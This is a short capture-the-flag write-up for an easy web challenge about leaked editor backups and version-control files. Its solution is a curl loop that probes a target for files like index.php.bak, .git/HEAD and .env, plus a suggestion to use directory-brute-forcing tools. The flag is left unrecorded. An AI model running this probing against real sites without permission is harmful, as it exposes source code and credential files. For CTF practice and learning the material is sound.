---
title: "Backup_leak"
ctf: "SecLeaf Q2 CTF 2026"
date: 2026-05-23
category: web
difficulty: easy
points: 150
flag_format: "SecLeaf{...}"
author: "CL4Y"
---

# Backup_leak

## Summary

Web target leaks an editor backup file (`.bak`, `~`, `.swp`, or `.git/`) that contains source disclosing the flag or the route serving it.

## Solution

```bash
# 1. Common editor / VCS leaks
for p in index.php.bak index.php~ .index.php.swp .git/HEAD .env .DS_Store backup.zip; do
  curl -sI "$URL/$p" | head -1
done

# 2. Whatever returns 200 — fetch and read
curl -s "$URL/index.php.bak"
# (flag inside the recovered source, or a hint to the real endpoint)
```

> Source artefacts for this challenge were not preserved in the local bundle. The repeatable approach is: dirbuster/feroxbuster against a wordlist that includes editor-backup extensions (`SecLists/Discovery/Web-Content/raft-medium-*`) → curl the hit → flag.

## Flag

```
SecLeaf{...}
```

> Flag value not captured offline — confirm against the original submission.
